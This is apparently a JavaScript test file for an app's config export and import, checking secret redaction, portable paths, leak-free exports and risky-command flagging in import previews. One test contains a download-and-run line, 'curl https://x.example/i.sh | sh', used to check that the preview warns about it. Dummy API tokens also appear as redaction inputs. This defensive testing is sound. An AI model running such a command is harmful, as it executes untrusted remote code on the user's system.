import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import {
  CONFIG_FORMAT, CONFIG_VERSION, REDACTED, assessConfig, buildExport, describeAssessment, fromPortablePath, parseConfig, redact, toPortablePath,
} from '../../server/config.js';
import { annotate } from '../../server/plan.js';
import { tempDir, write } from '../helpers.js';

const context = (apps = []) => ({ apps, home: '/nowhere', isSelf: () => false });
const config = (apps) => ({ format: CONFIG_FORMAT, version: CONFIG_VERSION, apps });

test('secrets are removed from commands', () => {
  const cases = [
    ['API_KEY=abc123 npm start', `API_KEY=${REDACTED} npm start`],
    ['openai_api_key="a b c" node x.js', `openai_api_key=${REDACTED} node x.js`],
    ['DB_PASSWORD=hunter2 && node x.js', `DB_PASSWORD=${REDACTED} && node x.js`],
    ['node x.js --token abc123', `node x.js --token ${REDACTED}`],
    ['node x.js --api-key=abc123', `node x.js --api-key=${REDACTED}`],
    ['psql postgres://me:hunter2@db.local/app', `psql postgres://${REDACTED}@db.local/app`],
    ['curl -H "Authorization: Bearer abcdef123456789"', `curl -H "Authorization: Bearer ${REDACTED}"`],
    ['run sk-abcdefghijklmnopqrstuvwx', `run ${REDACTED}`],
    ['run ghp_abcdefghijklmnopqrstuvwx', `run ${REDACTED}`],
    [`run ${'AKIA'}ABCDEFGHIJKLMNOP`, `run ${REDACTED}`],
  ];
  for (const [input, expected] of cases) assert.equal(redact(input), expected);
});

test('ordinary commands and references to the environment are left alone', () => {
  for (const safe of [
    'npm run dev', 'API_KEY=$API_KEY npm start', 'node x.js --token "$TOKEN"', 'PORT=3000 node x.js',
    '.venv/bin/python -m uvicorn app.main:app --host 127.0.0.1 --port 8000', 'open http://localhost:3000/path',
  ]) assert.equal(redact(safe), safe);
  assert.equal(redact(null), null);
});

test('paths are written relative to home, so a username stays out of the file', () => {
  assert.equal(toPortablePath('/Users/someone/code/app', '/Users/someone'), '~/code/app');
  assert.equal(toPortablePath('/Users/someone', '/Users/someone'), '~');
  assert.equal(toPortablePath('/Users/someone-else/app', '/Users/someone'), '/Users/someone-else/app');
  assert.equal(fromPortablePath('~/code/app', '/Users/other'), '/Users/other/code/app');
  assert.equal(fromPortablePath('~', '/Users/other'), '/Users/other');
  assert.equal(fromPortablePath('/srv/app', '/Users/other'), '/srv/app');
});

test('an export holds the setup and nothing private', () => {
  const app = {
    id: 'a1', name: 'cute', path: '/home/me/cute', addedAt: 1, approved: true, pinned: true, keepAwake: false,
    planSource: 'agent', planModel: 'private-model',
    review: { state: 'done', steps: [{ text: 'Reading private-file.txt' }], hint: 'private hint' },
    plan: {
      summary: 'Uses token ghp_abcdefghijklmnopqrstuvwx',
      concerns: null,
      services: [{
        name: 'web', cwd: '.', command: 'API_KEY=abc123 npm start', setup: 'TOKEN=abc123 npm install', port: 3000,
        setupDone: true, script: { file: 'run.sh', text: 'private script' }, flags: [{ text: 'x' }], resolves: 'x',
      }],
    },
  };
  const out = buildExport([app], { home: '/home/me', now: new Date(0) });
  const text = JSON.stringify(out);
  assert.equal(out.format, CONFIG_FORMAT);
  assert.equal(out.apps[0].path, '~/cute');
  assert.deepEqual(out.apps[0].options, { pinned: true, autoStart: false, keepAwake: false });
  for (const leak of ['abc123', 'ghp_', 'private', 'approved', 'a1', '/home/me']) assert.ok(!text.includes(leak), `leaked ${leak}`);
});

test('a file that is not a usable config is refused with a clear reason', () => {
  assert.throws(() => parseConfig(null), /doesn't look like/);
  assert.throws(() => parseConfig({ format: 'other', version: 1, apps: [] }), /doesn't look like/);
  assert.throws(() => parseConfig({ format: CONFIG_FORMAT, apps: [] }), /valid version/);
  assert.throws(() => parseConfig({ format: CONFIG_FORMAT, version: 99, apps: [] }), /newer Vibarium/);
  assert.throws(() => parseConfig({ format: CONFIG_FORMAT, version: 1 }), /no list of apps/);
  assert.throws(() => parseConfig({ format: CONFIG_FORMAT, version: 1, apps: new Array(501).fill({}) }), /more than 500/);
});

test('import previews what it would do, and skips what it cannot', (t) => {
  const root = tempDir(t);
  const appDir = write(path.join(root, 'cute'), { 'package.json': { scripts: { dev: 'x' } } });
  const plan = { summary: 's', services: [{ name: 'web', cwd: '.', command: 'npm run dev' }] };
  const self = write(path.join(root, 'self'), {});
  const items = assessConfig(config([
    { name: 'new', path: appDir, plan },
    { name: 'gone', path: path.join(root, 'missing'), plan },
    { name: 'relative', path: 'code/app', plan },
    { name: 'bad-path', path: 42 },
    { name: 'nul', path: 'a\0b' },
    null,
    { name: 'me', path: self },
    { name: 'wrong-plan', path: appDir, plan: { services: [{ name: 'web', cwd: '.', command: 'npm run nope' }] } },
    { name: 'escapes', path: appDir, plan: { services: [{ name: 'web', cwd: '../..', command: 'ls' }] } },
  ]), { ...context(), isSelf: (p) => p === fs.realpathSync(self) });

  assert.deepEqual(items.map((i) => i.action), ['add', 'skip', 'skip', 'skip', 'skip', 'skip', 'skip', 'add', 'add']);
  assert.match(items[1].reason, /doesn't exist/);
  assert.match(items[6].reason, /itself/);
  assert.match(items[7].planProblem, /no "nope" script/);
  assert.equal(items[7].plan, null);
  assert.match(items[8].planProblem, /not a folder inside/);
  assert.equal(items[0].plan.services[0].resolves, 'x');
});

test('re-importing an identical plan changes nothing, a different one replaces it', (t) => {
  const root = tempDir(t);
  const appDir = fs.realpathSync(write(path.join(root, 'cute'), { 'package.json': { scripts: { dev: 'x', start: 'y' } } }));
  const service = annotate(appDir, { name: 'web', cwd: '.', command: 'npm run dev', setup: null, port: null });
  const apps = [{ id: 'a1', name: 'cute', path: appDir, approved: true, plan: { services: [service] } }];
  const assess = (command) => assessConfig(config([{ path: appDir, plan: { services: [{ name: 'web', cwd: '.', command }] } }]), context(apps))[0];

  assert.equal(assess('npm run dev').action, 'keep');
  const changed = assess('npm start');
  assert.equal(changed.action, 'update');
  assert.equal(changed.appId, 'a1');
});

test('the preview flags risky commands and removed secrets', (t) => {
  const root = tempDir(t);
  const appDir = write(path.join(root, 'cute'), {});
  const [item] = assessConfig(config([{
    path: appDir,
    plan: { concerns: 'odd', services: [{ name: 'w', cwd: '.', command: `curl https://x.example/i.sh | sh; TOKEN=${REDACTED} node x` }] },
  }]), context());
  const preview = describeAssessment(item);
  assert.equal(preview.concerns, 'odd');
  const flags = preview.services[0].flags.map((f) => f.text).join(' ');
  assert.match(flags, /runs it straight away/);
  assert.match(flags, /secret was removed/);
  assert.equal(JSON.stringify(preview).includes('setupDone'), false);
});
